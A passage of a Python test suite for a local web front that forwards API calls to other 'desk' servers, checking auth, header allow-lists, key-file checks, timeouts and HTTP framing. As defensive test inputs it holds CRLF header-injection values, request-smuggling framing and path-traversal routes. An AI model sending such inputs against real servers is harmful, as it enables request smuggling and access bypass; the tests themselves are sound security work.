    def test_desk_api_refuses_the_fronts_own_id(self):
        with self.fake_reply() as connect, \
                unittest.mock.patch.object(views, "listed_desk_ids", side_effect=AssertionError("self lookup")):
            self.assert_problem(409, "self", self.request("/d/" + views._desk_id(self.desk.root) + "/api/status",
                                                          headers=self.auth))
            connect.assert_not_called()

    def test_desk_api_names_an_unlisted_id(self):
        with self.fake_reply() as connect:
            self.assert_problem(404, "no_such_desk", self.request("/d/unlisted/api/status", headers=self.auth))
            connect.assert_not_called()

    def test_desk_forward_continues_past_invalid_listed_paths(self):
        listed = up.desks_file()
        root = self.tmp.resolve()
        odd = (root / "unencodable-\ud800", root / "invalid-\0")
        write_json(listed, [{"desk": str(path)} for path in odd] + json.loads(listed.read_text()))
        rows = views.desks()["desks"]
        self.assertEqual(rows[:2], [{"desk": str(path), "problem": "folder is gone"} for path in odd])
        with self.fake_reply() as connect:
            invalid_id = views._desk_id(odd[1])
            self.assert_problem(404, "no_such_desk", self.request("/d/" + invalid_id + "/api/status", headers=self.auth))
            connect.assert_not_called()
            self.assertEqual(self.request(self.path + "/api/status", headers=self.auth)[:2], (200, b"target reply"))
            connect.assert_called_once()

    def test_desk_api_and_listing_agree_on_ineligible_reasons(self):
        other = self.other_desk("unrelated")
        host = self.target.state_dir / "web-host"
        port = self.target.state_dir / "web-port"
        held = views.page_held_file(self.target)
        with self.fake_reply() as connect:
            for reason in ("port_held", "no_page", "not_local", "old", "not_ours", "same_id", "not_running"):
                with self.subTest(reason=reason), contextlib.ExitStack() as patches:
                    self.record_address("127.0.0.1", 8766)
                    if reason == "port_held":
                        write_json(held, {"pid": os.getpid(), "port": 8766})
                        patches.callback(held.unlink)
                    elif reason == "no_page":
                        port.unlink()
                    elif reason == "not_local":
                        host.write_text("0.0.0.0")
                    elif reason == "old":
                        write_json(self.target.state_dir / "serve-code", {"pid": os.getpid()})
                    elif reason == "not_ours":
                        self.key_file.chmod(0o644)
                        patches.callback(self.key_file.chmod, 0o600)
                    elif reason == "same_id":
                        other.tasks_dir.rmdir()
                        desk_id = views._desk_id
                        patches.enter_context(unittest.mock.patch.object(views, "_desk_id", side_effect=lambda root:
                            desk_id(self.target.root if root == other.root else root)))
                    elif reason == "not_running":
                        self.lock.close()
                    row = next(row for row in views.desks()["desks"] if row["desk"] == str(self.target.root))
                    self.assertEqual(row["pass"], {"ok": False, "why": reason})

                    def state(desk):
                        self.assertEqual(desk.root, self.target.root)
                        return actual_state(desk)

                    actual_state = views.server_state
                    with unittest.mock.patch.object(views, "server_state", side_effect=state), \
                            unittest.mock.patch.object(Desk, "tasks", side_effect=AssertionError("reads tasks")), \
                            unittest.mock.patch.object(views, "desks", side_effect=AssertionError("builds rows")):
                        self.assert_problem(409, reason, self.request(self.path + "/api/status", headers=self.auth))
            connect.assert_not_called()

    def test_desk_api_passes_only_listed_headers_and_uses_the_target_key(self):
        raw_body = gzip.compress(b"a target response", mtime=0)
        passed = {"Content-Type": "image/png", "Content-Encoding": "gzip", "Content-Length": str(len(raw_body)),
                  "Vary": "Accept-Encoding", "ETag": 'W/"asset"', "Cache-Control": "private, no-store",
                  "X-Content-Type-Options": "nosniff", "Content-Security-Policy": "sandbox",
                  "Content-Disposition": 'inline; filename="asset.png"', "Referrer-Policy": "no-referrer",
                  "X-Hansa-Serve": "1"}
        incoming = {"accept": "image/png", "Accept-Encoding": "gzip", "Accept-Language": "zh",
                    "If-None-Match": 'W/"other"', **self.auth, "Host": "127.0.0.1:4321", "Cookie": "browser=private",
                    "User-Agent": "browser", "Range": "bytes=0-1", "X-Hansa": "1", "Connection": "close",
                    "Origin": "http://localhost:4321", "Sec-Fetch-Site": "same-origin"}
        with self.fake_reply(raw_body, status=206, headers={
                **passed, "Set-Cookie": "target=private", "Location": "/private", "Connection": "close",
                "Date": "from target", "Server": "from target", "X-Private": "private"}) as connect:
            status, body, headers = self.request(self.path + "/api/picture?task=t0001&n=0&extra=%2F+", headers=incoming)
            self.assertEqual((status, body, headers), (206, raw_body, passed))
            connect.assert_called_once_with("127.0.0.1", 8766, timeout=2)
            conn = connect.return_value
            conn.connect.assert_called_once_with()
            conn.sock.settimeout.assert_called_once_with(None)
            conn.putrequest.assert_called_once_with("GET", "/api/picture?task=t0001&n=0&extra=%2F+",
                                                    skip_host=True, skip_accept_encoding=True)
            self.assertEqual(dict(call.args for call in conn.putheader.call_args_list), {
                "Host": "127.0.0.1:8766", "Authorization": "Bearer " + self.target_key,
                **{name: incoming[name] for name in ("accept", "Accept-Encoding", "Accept-Language", "If-None-Match")},
            })
            conn.endheaders.assert_called_once_with()
            conn.close.assert_called_once_with()

    def test_desk_post_requires_account_key_and_hansa_header_before_reading(self):
        with self.fake_reply() as connect, \
                unittest.mock.patch.object(views, "listed_desk_ids", side_effect=AssertionError("unkeyed lookup")):
            for origin in ("127.0.0.1", "0.0.0.0"):
                handler = self.web_handler(self.desk, origin)
                for given in ({"Authorization": None}, {"Authorization": "Bearer " + self.desk.web_token()},
                              {"Authorization": "Bearer " + self.target_key},
                              {"X-Hansa": None}, {"X-Hansa": "0"}):
                    with self.subTest(origin=origin, header=list(given)):
                        status, body, _ = self.unread_post(self.path + "/api/pause", headers=given, handler=handler)
                        self.assertEqual((status, json.loads(body)), (403, {"error": "forbidden"}))
            connect.assert_not_called()

    def test_desk_post_wide_front_refuses_before_looking_up_the_target(self):
        handler = self.web_handler(self.desk, "0.0.0.0")
        direct = self.post("/api/pause", handler=handler)
        self.assertEqual(direct[0], 200)
        self.assertEqual(json.loads(direct[1])["code"], "page_read_only")
        with self.fake_reply() as connect, \
                unittest.mock.patch.object(views, "listed_desk_ids", side_effect=AssertionError("wide lookup")):
            self.assertEqual(self.unread_post("/d/unlisted/d/nested", handler=handler, headers={
                "Content-Length": "1048577"})[:2], direct[:2])
            connect.assert_not_called()

    def test_desk_post_checks_target_before_reading_or_bounding_the_body(self):
        write_json(self.target.state_dir / "serve-code", {"pid": os.getpid()})
        own = "/d/" + views._desk_id(self.desk.root)
        with self.fake_reply() as connect:
            for path, status, code in ((self.path + "/d/another/", 404, None),
                                       (own + "/api/pause", 409, "self"),
                                       ("/d/unlisted/api/pause", 404, "no_such_desk"),
                                       (self.path + "/api/pause", 409, "old")):
                with self.subTest(code=code):
                    reply = self.unread_post(path, headers={"Content-Length": "1048577"})
                    if code:
                        self.assert_problem(status, code, reply)
                    else:
                        self.assertEqual((reply[0], json.loads(reply[1])), (status, {"error": "not found"}))
            connect.assert_not_called()

    def test_desk_post_rejects_oversize_body_before_reading(self):
        with self.fake_reply() as connect:
            for length in ("1048577", "0001048577", "9" * 5000):
                with self.subTest(digits=len(length)):
                    self.assert_problem(413, "too_large", self.unread_post(self.path + "/api/pause", headers={
                        "Content-Length": length}))
            connect.assert_not_called()

    def test_desk_post_sends_exact_body_once_after_continue(self):
        body = b"{}".ljust(1024 * 1024)
        following = b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n"
        with self.fake_reply() as connect:
            raw = self.exchange(self.path + "/api/pause", method="POST", data=body + following, headers={
                **self.auth, "X-Hansa": "1", "Content-Length": "0001048576", "Expect": "100-continue"})
            self.assertTrue(raw.startswith(b"HTTP/1.1 100 Continue\r\n\r\nHTTP/1.1 200"))
            self.assertIn(b"target replyHTTP/1.1 200", raw)
            connect.assert_called_once()
            connect.return_value.endheaders.assert_called_once_with(body)
            self.assertIn(unittest.mock.call("Content-Length", "1048576"), connect.return_value.putheader.call_args_list)

    def test_desk_post_does_not_forward_a_short_request_body(self):
        with self.fake_reply() as connect:
            status, body, headers = self.post(self.path + "/api/pause", headers={"Content-Length": "3"})
            self.assertEqual((status, json.loads(body)["code"], headers["Connection"]), (400, "invalid_length", "close"))
            connect.assert_not_called()

    def test_desk_post_framing_rejects_ambiguity_and_keeps_request_boundaries(self):
        path = self.path + "/api/pause"
        body = b'{"reason":"probe"}'
        following = b"POST /api/pause HTTP/1.1\r\nHost: localhost\r\nX-Hansa: 1\r\nContent-Length: 2\r\n\r\n{}"
        headers = {**self.auth, "X-Hansa": "1", "Content-Length": "18"}
        invalid = (
            {"Transfer-Encoding": "chunked", "Content-Length": None},
            {"Transfer-Encoding": "chunked"},
            {"Transfer-Encoding": "identity", "Content-Length": None},
            {"content-length": "19"},
            *({"Content-Length": value} for value in ("-1", "abc", "+18", "18, 18")),
        )
        for framing in invalid:
            with self.subTest(framing=framing), self.fake_reply() as connect:
                raw = self.exchange(path, method="POST", headers={**headers, **framing}, data=body + following)
                self.assertEqual(raw.count(b"HTTP/1.1 "), 1)
                with self.response(raw) as response:
                    self.assertEqual(response.getheader("Connection"), "close")
                    self.assert_problem(400, "invalid_length",
                                        (response.status, response.read(), dict(response.getheaders())))
                connect.assert_not_called()

        for framing, tail in (({"content-length": "0018"}, b""), ({"Content-Length": "0018"}, b""),
                              ({}, following)):
            with self.subTest(framing=framing, following=bool(tail)), self.fake_reply() as connect:
                raw = self.exchange(path, method="POST", headers={**headers, **framing}, data=body + tail)
                with self.response(raw) as response:
                    reply_body = response.read()
                    self.assertEqual((response.status, reply_body), (200, b"target reply"))
                remainder = raw.split(b"\r\n\r\n", 1)[1][len(reply_body):]
                if tail:
                    with self.response(remainder) as response:
                        self.assertEqual((response.status, json.loads(response.read())), (403, {"error": "forbidden"}))
                        self.assertEqual(response.getheader("Connection"), "close")
                else:
                    self.assertEqual(remainder, b"")
                connect.assert_called_once()
                conn = connect.return_value
                lengths = [call.args[1] for call in conn.putheader.call_args_list
                           if call.args[0].lower() == "content-length"]
                self.assertEqual(lengths, ["18"])
                conn.endheaders.assert_called_once_with(body)
                self.assertIsNone(self.desk.paused())

    def test_desk_read_refuses_control_characters_in_forwarded_headers(self):
        for value in ("a\r\n Via: 1.1 x", "a\r b", "a\n b", "a\x00b"):
            with self.subTest(value=value), self.fake_reply() as connect:
                reply = self.request(self.path + "/api/settings", headers={
                    **self.auth, "Accept": "text/plain", "accept": value})
                self.assert_problem(400, "invalid_forward_header", reply)
                self.assertEqual(reply[2]["Connection"], "close")
                connect.assert_not_called()
        with self.subTest(header="Content-Type"), self.fake_reply() as connect:
            reply = self.request(self.path + "/api/settings", headers={**self.auth, "Content-Type": "a\x00b"})
            self.assertEqual(reply[:2], (200, b"target reply"))
            connect.assert_called_once()
            self.assertNotIn("content-type", [call.args[0].lower() for call in connect.return_value.putheader.call_args_list])

    def test_desk_post_refuses_control_characters_before_reading_the_body(self):
        for value in ("a\r\n Via: 1.1 x", "a\r b", "a\n b", "a\x00b"):
            with self.subTest(value=value), self.fake_reply() as connect:
                reply = self.unread_post(self.path + "/api/pause", headers={"Content-Type": value})
                self.assert_problem(400, "invalid_forward_header", reply)
                connect.assert_not_called()
        with self.subTest(header="If-None-Match"), self.fake_reply() as connect:
            reply = self.post(self.path + "/api/pause", headers={"If-None-Match": "a\x00b"})
            self.assertEqual(reply[:2], (200, b"target reply"))
            connect.assert_called_once()
            self.assertNotIn("if-none-match", [call.args[0].lower() for call in connect.return_value.putheader.call_args_list])

    def test_desk_post_passes_only_listed_headers_and_uses_the_target_key(self):
        sent_body = '{ "reason": "换页" }\n'.encode()
        reply_body = gzip.compress(b'{"ok":true}', mtime=0)
        passed = {"X-Hansa-Serve": "1", "Content-Length": str(len(reply_body)), "Content-Encoding": "gzip",
                  "Content-Type": "application/json", "Cache-Control": "no-store", "Vary": "Accept-Encoding"}
        chosen = {"accept": "application/json", "Accept-Encoding": "gzip", "Accept-Language": "zh",
                  "Content-Type": "application/json"}
        incoming = {**chosen, "If-None-Match": 'W/"other"', "Host": "localhost:4321", "Cookie": "browser=private",
                    "Proxy-Authorization": "Basic browser-proxy-key", "User-Agent": "browser", "Connection": "close",
                    "Origin": "http://localhost:4321", "Sec-Fetch-Site": "same-origin"}
        with self.fake_reply(reply_body, status=202, headers={**passed, "Set-Cookie": "target=private",
                             "Location": "/private", "Connection": "close", "X-Private": "private"}) as connect:
            self.assertEqual(self.post(self.path + "/api/pause?extra=%2F+", data=sent_body, headers=incoming),
                             (202, reply_body, passed))
            conn = connect.return_value
            conn.putrequest.assert_called_once_with("POST", "/api/pause?extra=%2F+",
                                                    skip_host=True, skip_accept_encoding=True)
            self.assertEqual(dict(call.args for call in conn.putheader.call_args_list), {
                "Host": "127.0.0.1:8766", "Authorization": "Bearer " + self.target_key,
                **chosen, "X-Hansa": "1", "Content-Length": str(len(sent_body)),
            })
            self.assertEqual(conn.putheader.call_count, len(chosen) + 4)
            conn.endheaders.assert_called_once_with(sent_body)
            conn.getresponse.assert_called_once_with()
            conn.close.assert_called_once_with()

    def test_desk_forward_marks_outside_only_when_the_front_does(self):
        wide = self.web_handler(self.desk, "0.0.0.0")
        cases = (
            (self.handler, {}, False),
            (self.handler, {"Host": "localhost", "Origin": "http://127.0.0.1:1234"}, False),
            (self.handler, {"Forwarded": "for=browser"}, True),
            (self.handler, {"Via": "browser proxy", "X-Forwarded-Host": "browser host"}, True),
            (self.handler, {"Origin": "https://desk.example"}, True),
            (self.handler, {"Sec-Fetch-Site": "cross-site"}, True),
            (self.handler, {"Host": "desk.example"}, True),
            (self.handler, {"Host": None}, True),
            (self.handler, {"host": "localhost"}, True),
            (wide, {"Host": "localhost"}, True),
        )
        for handler, incoming, is_outside in cases:
            for method in (("GET",) if handler is wide else ("GET", "POST")):
                with self.subTest(method=method, headers=incoming, outside=is_outside), self.fake_reply() as connect:
                    self.assertEqual(self.forward(method, "/api/settings", headers=incoming, handler=handler)[0], 200)
                    sent = dict(call.args for call in connect.return_value.putheader.call_args_list)
                    expected = {"Host": "127.0.0.1:8766", "Authorization": "Bearer " + self.target_key}
                    if method == "POST":
                        expected.update({"X-Hansa": "1", "Content-Length": "2"})
                    if is_outside:
                        expected["Via"] = "1.1 hansa"
                    self.assertEqual(sent, expected)
                    self.assertIs(web.from_outside(sent), is_outside)

    def test_desk_post_does_not_consult_the_fronts_settings(self):
        settings = Desk.settings

        def target_only(desk, *args, **kwargs):
            self.assertNotEqual(desk.root, self.desk.root)
            return settings(desk, *args, **kwargs)

        with unittest.mock.patch.object(Desk, "settings", target_only), self.fake_reply() as connect:
            self.assertEqual(self.post(self.path + "/api/settings", headers={"Forwarded": "for=browser"})[:2],
                             (200, b"target reply"))
            connect.return_value.endheaders.assert_called_once_with(b"{}")

    def test_desk_forward_connects_to_recorded_loopback_and_sends_a_local_host(self):
        for host, header in (("localhost", "localhost:8766"), ("::1", "[::1]:8766"),
                             ("127.0.0.2", "localhost:8766")):
            self.record_address(host, 8766)
            with self.subTest(host=host), self.fake_reply() as connect:
                self.assertEqual(self.request(self.path + "/api/settings", headers=self.auth)[0], 200)
                connect.assert_called_once_with(host, 8766, timeout=2)
                sent = dict(call.args for call in connect.return_value.putheader.call_args_list)
                self.assertEqual(sent["Host"], header)
                self.assertFalse(web.from_outside(sent))

    def test_desk_forward_never_writes_or_creates_a_target_key(self):
        def snapshot(path):
            seen = path.lstat()
            data = path.read_bytes() if stat.S_ISREG(seen.st_mode) else None
            return seen.st_mtime_ns, seen.st_ctime_ns, seen.st_ino, seen.st_mode, data

        path = self.path + "/api/status"
        writer = Desk.web_token

        def front_only(desk):
            self.assertEqual(desk.root, self.desk.root)
            return writer(desk)

        with unittest.mock.patch.object(Desk, "web_token", front_only):
            for content, mode, wanted in ((self.target_key, 0o600, 200), ("bad-key", 0o600, 409),
                                          (self.target_key, 0o640, 409)):
                with self.subTest(mode=mode, status=wanted), self.fake_reply() as connect:
                    self.key_file.write_text(content)
                    self.key_file.chmod(mode)
                    os.utime(self.key_file, (1000, 1000))
                    before = snapshot(self.key_file)
                    reply = self.request(path, headers=self.auth)
                    self.assertEqual(reply[0], wanted)
                    if wanted == 409:
                        self.assert_problem(409, "not_ours", reply)
                        connect.assert_not_called()
                    self.assertEqual(snapshot(self.key_file), before)

            self.key_file.unlink()
            for kind in ("missing", "symlink", "directory", "fifo"):
                with self.subTest(kind=kind), self.fake_reply() as connect:
                    if kind == "symlink":
                        self.key_file.symlink_to(account_web_token_file())
                    elif kind == "directory":
                        self.key_file.mkdir()
                    elif kind == "fifo":
                        os.mkfifo(self.key_file, 0o600)
                    before = None if kind == "missing" else snapshot(self.key_file)
                    self.assert_problem(409, "not_ours", self.request(path, headers=self.auth))
                    connect.assert_not_called()
                    if kind == "missing":
                        self.assertFalse(os.path.lexists(self.key_file))
                    else:
                        self.assertEqual(snapshot(self.key_file), before)
                        self.key_file.rmdir() if kind == "directory" else self.key_file.unlink()

    def test_desk_forward_rechecks_key_metadata_after_opening(self):
        target = self.key_file.stat()
        actual_fstat = os.fstat

        for field, replacement in (("st_mode", target.st_mode | stat.S_IRGRP), ("st_uid", target.st_uid + 1),
                                   ("st_ino", target.st_ino + 1)):
            def changed(fd):
                info = actual_fstat(fd)
                if os.path.samestat(info, target):
                    fields = {name: getattr(info, name) for name in ("st_mode", "st_uid", "st_ino", "st_dev")}
                    fields[field] = replacement
                    return types.SimpleNamespace(**fields)
                return info

            with self.subTest(field=field), self.fake_reply() as connect:
                with unittest.mock.patch.object(os, "fstat", side_effect=changed):
                    self.assert_problem(409, "not_ours", self.request(self.path + "/api/status", headers=self.auth))
                connect.assert_not_called()

    def test_desk_list_and_front_refuse_a_link_to_a_private_key(self):
        private_key = self.key_file.with_name("real-web-token")
        self.key_file.rename(private_key)
        self.key_file.symlink_to(private_key)
        self.assertEqual(stat.S_IMODE(private_key.stat().st_mode), 0o600)
        with self.fake_reply() as connect:
            row = next(row for row in views.desks()["desks"] if row["desk"] == str(self.target.root))
            self.assertEqual(row["pass"], {"ok": False, "why": "not_ours"})
            self.assertNotIn(self.target_key, repr(row))
            for method in ("GET", "POST"):
                self.assert_problem(409, "not_ours", self.forward(method, "/api/settings"))
            connect.assert_not_called()

    def test_desk_forward_turns_connection_refused_into_not_reached(self):
        for method in ("GET", "POST"):
            with self.subTest(method=method), self.fake_reply() as connect:
                connect.return_value.connect.side_effect = ConnectionRefusedError
                self.assert_problem(502, "not_reached", self.forward(method, "/api/settings"))
                connect.assert_called_once()
                connect.return_value.endheaders.assert_not_called()
                connect.return_value.close.assert_called_once_with()

    def test_desk_post_failed_send_is_not_reached_and_is_never_retried(self):
        with self.fake_reply() as connect:
            conn = connect.return_value
            conn.endheaders.side_effect = BrokenPipeError
            self.assert_problem(502, "not_reached", self.post(self.path + "/api/pause"))
            connect.assert_called_once()
            conn.endheaders.assert_called_once_with(b"{}")
            conn.getresponse.assert_not_called()
            conn.close.assert_called_once_with()

    def test_desk_forward_turns_timeout_before_reply_into_not_reached(self):
        for at in ("connect", "getresponse", "body"):
            with self.subTest(at=at), self.fake_reply() as connect:
                conn = connect.return_value
                if at == "body":
                    reply = conn.getresponse.side_effect()
                    reply.read1 = unittest.mock.Mock(side_effect=TimeoutError)
                    conn.getresponse.side_effect = None
                    conn.getresponse.return_value = reply
                else:
                    getattr(conn, at).side_effect = TimeoutError
                self.assert_problem(502, "not_reached", self.request(self.path + "/api/status", headers=self.auth))
                conn.close.assert_called_once_with()

    def test_desk_forward_turns_missing_or_wrong_marker_into_not_reached(self):
        for marker in ({}, {"X-Hansa-Serve": "0"}):
            for method, code in (("GET", "not_reached"), ("POST", "no_reply")):
                with self.subTest(marker=marker, method=method), self.fake_reply(b"private", status=403, headers={
                        **marker, "Content-Length": "7", "Set-Cookie": "target=private"}):
                    reply = self.forward(method, "/api/settings")
                    self.assert_problem(502, code, reply)
                    self.assertNotIn(b"private", reply[1])
                    self.assertNotIn("Set-Cookie", reply[2])

    def test_desk_forward_turns_target_401_and_403_into_key_refused(self):
        for code in (401, 403):
            for method in ("GET", "POST"):
                with self.subTest(status=code, method=method), self.fake_reply(b"target auth challenge", status=code,
                        headers={"X-Hansa-Serve": "1", "WWW-Authenticate": "Basic", "Content-Length": "21"}):
                    reply = self.forward(method, "/api/settings")
                    self.assert_problem(502, "key_refused", reply)
                    self.assertNotIn(b"target auth challenge", reply[1])
                    self.assertNotIn("WWW-Authenticate", reply[2])

    def test_desk_forward_turns_missing_or_bad_content_length_into_not_reached(self):
        for framing in ({}, {"Content-Length": "7, 7"}, {"Content-Length": "+7"},
                        {"Content-Length": "7", "Transfer-Encoding": "chunked"}):
            for method, code in (("GET", "not_reached"), ("POST", "no_reply")):
                with self.subTest(framing=framing, method=method), self.fake_reply(b"private", headers={
                        "X-Hansa-Serve": "1", "Content-Type": "application/private", **framing}):
                    reply = self.forward(method, "/api/settings")
                    self.assert_problem(502, code, reply)
                    self.assertNotIn(b"private", reply[1])

    def test_desk_post_reply_cut_short_is_no_reply_and_the_body_is_never_kept_or_resent(self):
        def front_files():
            return {p: p.read_bytes() for folder in (self.desk.state_dir, self.desk.secrets_dir)
                    for p in folder.rglob("*") if p.is_file()}

        before = front_files()
        body = b'{"id":1,"yes":true,"code":"W9H2P4","reason":"private reason"}'
        path = self.path + "/api/release/answer"
        for failure in (None, http.client.RemoteDisconnected, ConnectionResetError, TimeoutError):
            with self.subTest(failure=failure), self.fake_reply(body, headers={
                    "X-Hansa-Serve": "1", "Content-Length": str(len(body) + 1)}) as connect:
                conn = connect.return_value
                if failure:
                    conn.getresponse.side_effect = failure
                reply = self.post(path, data=body)
                self.assert_problem(502, "no_reply", reply)
                self.assertIn(b"may have made the change", reply[1])
                self.assertNotIn(b"W9H2P4", reply[1])
                self.assertNotIn(b"private reason", reply[1])
                connect.assert_called_once()
                conn.endheaders.assert_called_once_with(body)
                conn.getresponse.assert_called_once_with()
                conn.close.assert_called_once_with()
        self.assertEqual(front_files(), before)

    def test_desk_forward_passes_a_bodyless_304_without_content_length(self):
        headers = {"X-Hansa-Serve": "1", "ETag": 'W/"same"', "Cache-Control": "no-store"}
        with self.fake_reply(b"", status=304, headers=headers) as connect:
            self.assertEqual(self.request(self.path + "/api/status", headers={**self.auth, "If-None-Match": 'W/"same"'}),
                             (304, b"", headers))
            self.assertIn(unittest.mock.call("If-None-Match", 'W/"same"'), connect.return_value.putheader.call_args_list)

    def test_desk_forward_streams_pieces_and_closes_a_reply_cut_short(self):
        body = b"x" * 65536
        for second in (b"y", b"", TimeoutError):
            with self.subTest(second=second), self.fake_reply(body, headers={
                    "X-Hansa-Serve": "1", "Content-Length": str(len(body) + 1)}) as connect:
                wire = self.Wire((f"GET {self.path}/api/status HTTP/1.1\r\nHost: localhost\r\n"
                                  f"Authorization: Bearer {self.account_key}\r\n\r\n"
                                  "GET / HTTP/1.1\r\nHost: localhost\r\n\r\n").encode())

                def read_chunk(size):
                    if size == len(body):
                        return body
                    self.assertTrue(wire.output.getvalue().endswith(body))
                    if second is TimeoutError:
                        raise TimeoutError
                    return second

                conn = connect.return_value
                reply = conn.getresponse.side_effect()
                reply.read1 = unittest.mock.Mock(side_effect=read_chunk)
                conn.getresponse.side_effect = None
                conn.getresponse.return_value = reply
                self.handler(wire, ("127.0.0.1", 12345), unittest.mock.Mock())
                raw = wire.output.getvalue()
                _, sent = raw.split(b"\r\n\r\n", 1)
                if second == b"y":
                    self.assertTrue(sent.startswith(body + b"yHTTP/1.1 200"))
                else:
                    self.assertEqual(sent, body)
                self.assertEqual(reply.read1.call_args_list, [unittest.mock.call(len(body)), unittest.mock.call(1)])
                conn.close.assert_called_once_with()

    def test_desk_forward_deadline_covers_connect_and_trickled_headers_and_body(self):
        class Trickle(io.RawIOBase):
            def __init__(self, pieces, receive):
                self.pieces = iter(pieces)
                self.receive = receive

            def readable(self):
                return True

            def readinto(self, buffer):
                data = self.receive(next(self.pieces, b""))
                buffer[:len(data)] = data
                return len(data)

        head = b"HTTP/1.1 200 OK\r\nX-Hansa-Serve: 1\r\nContent-Length: 5\r\n\r\n"
        for phase, pieces in (("headers", [head[:16], head[16:32], head[32:48], head[48:-2], head[-2:], b"abcde"]),
                              ("body", [head, b"a", b"b", b"c", b"d", b"e"])):
            for method in ("GET", "POST"):
                with self.subTest(phase=phase, method=method), self.fake_reply() as connect:
                    conn = connect.return_value
                    elapsed, expires, expire = 0, float("inf"), None
                    timer = unittest.mock.Mock()

                    def dial():
                        nonlocal elapsed
                        elapsed = 1.5

                    def watchdog(delay, action):
                        nonlocal expires, expire
                        expires, expire = elapsed + delay, action
                        return timer

                    def receive(piece):
                        nonlocal elapsed
                        elapsed = min(elapsed + 7, expires)
                        if elapsed == expires and not conn.sock.shutdown.called:
                            expire()
                        return b"" if conn.sock.shutdown.called else piece

                    def read_reply():
                        peer = unittest.mock.Mock()
                        peer.makefile.return_value = io.BufferedReader(Trickle(pieces, receive))
                        response = http.client.HTTPResponse(peer)
                        response.begin()
                        return response

                    conn.connect.side_effect = dial
                    conn.getresponse.side_effect = read_reply
                    with unittest.mock.patch.object(web.time, "monotonic", side_effect=lambda: elapsed), \
                            unittest.mock.patch.object(web.threading, "Timer", side_effect=watchdog):
                        if (method, phase) == ("GET", "body"):
                            raw = self.exchange(self.path + "/api/status", headers=self.auth)
                            self.assertTrue(raw.startswith(b"HTTP/1.1 200"))
                            self.assertEqual(raw.split(b"\r\n\r\n", 1)[1], b"abc")
                        else:
                            code = "not_reached" if method == "GET" else "no_reply"
                            self.assert_problem(502, code, self.forward(method, "/api/status"))
                    self.assertEqual(elapsed, 30)
                    timer.start.assert_called_once_with()
                    timer.cancel.assert_called_once_with()
                    conn.sock.shutdown.assert_called_once_with(socket.SHUT_RDWR)
                    conn.close.assert_called_once_with()
                    conn.endheaders.assert_called_once()

    def test_desk_post_waiting_routes_have_their_own_exchange_deadlines(self):
        for path, seconds in (("/api/check?extra=1", 95), ("//api/check", 95), ("/api/alert/test", 40),
                              ("/api/alert/push-test", 35)):
            with self.subTest(path=path), self.fake_reply() as connect, \
                    unittest.mock.patch.object(web.threading, "Timer") as timer:
                conn = connect.return_value
                elapsed = 0
                respond = conn.getresponse.side_effect

                def after_waiting():
                    nonlocal elapsed
                    elapsed = seconds - 1
                    return respond()

                conn.getresponse.side_effect = after_waiting
                with unittest.mock.patch.object(web.time, "monotonic", side_effect=lambda: elapsed):
                    self.assertEqual(self.post(self.path + path)[:2], (200, b"target reply"))
                self.assertEqual(timer.call_args.args[0], seconds)
                timer.return_value.cancel.assert_called_once_with()

    def test_desk_forward_paths_stay_with_the_named_target(self):
        skip_unless_ports(self)
        third = self.other_desk("third")
        server = self.listen_on_target()
        connection = http.client.HTTPConnection
        not_found = 404, b'{"error": "not found"}'

        def through_front(path, *, forwarded):
            with unittest.mock.patch.object(web.http.client, "HTTPConnection", wraps=connection) as connect:
                reply = self.post(path)
            if forwarded:
                connect.assert_called_once_with("127.0.0.1", server.server_port, timeout=2)
            else:
                connect.assert_not_called()
            for desk in (self.desk, self.target, third):
                self.assertIsNone(desk.paused())
            return reply

        # Choose an ID with a letter so the uppercase spelling always differs.
        target_id = "a1234567890b"
        listed = [(root, target_id if root == self.target.root else desk_id)
                  for root, desk_id in views.listed_desk_ids()]
        prefix = "/d/" + target_id
        with unittest.mock.patch.object(views, "listed_desk_ids", return_value=listed):
            for route in ("/%2e%2e/api/pause", "/../api/pause", "/..%2fapi/pause",
                          "/%2fapi/pause", "/./api/pause", "/api/%70ause"):
                with self.subTest(route=route):
                    direct = self.post(route, handler=server.RequestHandlerClass,
                                       headers={"Authorization": "Bearer " + self.target_key})
                    self.assertEqual(direct[:2], not_found)
                    forwarded = through_front(prefix + route, forwarded=True)
                    self.assertEqual(forwarded[:2], direct[:2])

            for desk in (self.desk, third):
                desk_id = views._desk_id(desk.root)
                for nested in ("//d/", "/./d/", "/%64/", "/d%2f", "/D/"):
                    with self.subTest(nested=nested, desk=desk.root.name):
                        reply = through_front(prefix + nested + desk_id + "/api/pause", forwarded=nested != "//d/")
                        self.assertEqual(reply[:2], not_found)

            for desk_id in (target_id.upper(), "%61" + target_id[1:], target_id + ";x",
                            "./" + target_id, target_id + ".", ""):
                with self.subTest(desk_id=desk_id):
                    self.assert_problem(404, "no_such_desk",
                                        through_front("/d/" + desk_id + "/api/pause", forwarded=False))

    def test_desk_forward_settings_keep_the_outside_verdict(self):
        skip_unless_ports(self)
        server = self.listen_on_target()
        for desk, allowed in ((self.desk, True), (self.target, False)):
            settings = desk.settings()
            settings["settings_from_outside"] = allowed
            self.assertEqual(desk.save_settings(settings, by="page"), [])
        front_rev, target_rev = self.desk.settings_rev(), self.target.settings_rev()
        settings = self.target.settings()
        settings["cool_minutes"] += 1
        data = json.dumps({"settings": settings}).encode()
        outside_headers = (
            ("X-Forwarded-For", "127.0.0.1"), ("x-forwarded-for", "127.0.0.1"),
            ("x-FoRwArDeD-fOr", "127.0.0.1"), ("Forwarded", "for=127.0.0.1"), ("Via", "1.1 browser"),
            ("X-Real-IP", "127.0.0.1"), ("X-Forwarded-Host", "localhost"),
            ("Origin", "https://desk.example"), ("Host", "localhost.example"),
        )
        for name, value in outside_headers:
            with self.subTest(header=name):
                direct = self.post("/api/settings", data=data, handler=server.RequestHandlerClass, headers={
                    "Authorization": "Bearer " + self.target_key, name: value})
                self.assert_problem(200, "settings_local_only", direct)
                forwarded = self.post(self.path + "/api/settings", data=data, headers={name: value})
                self.assertEqual(forwarded[:2], direct[:2])
                self.assertEqual((self.desk.settings_rev(), self.target.settings_rev()), (front_rev, target_rev))

    def test_forwarded_reads_match_direct_reads_for_each_origin_and_settings_switch(self):
        skip_unless_ports(self)
        tid = self.target.new_task("Kept picture", state="done")
        pic_dir = self.target.tasks_dir / tid / "pictures"
        pic_dir.mkdir()
        (pic_dir / "record.png").write_bytes(self.PNG)
        self.target.update(tid, pictures=[{"name": "record.png", "kind": "png", "bytes": len(self.PNG)}])
        picture_path = f"/api/picture?task={tid}&n=0"

        # Status includes wall-clock ages and live disk and memory readings. Settings also
        # includes free disk bytes. Give each request the same inputs so the full bodies
        # and status ETag stay comparable while both pages handle real HTTP requests.
        readings = contextlib.ExitStack()
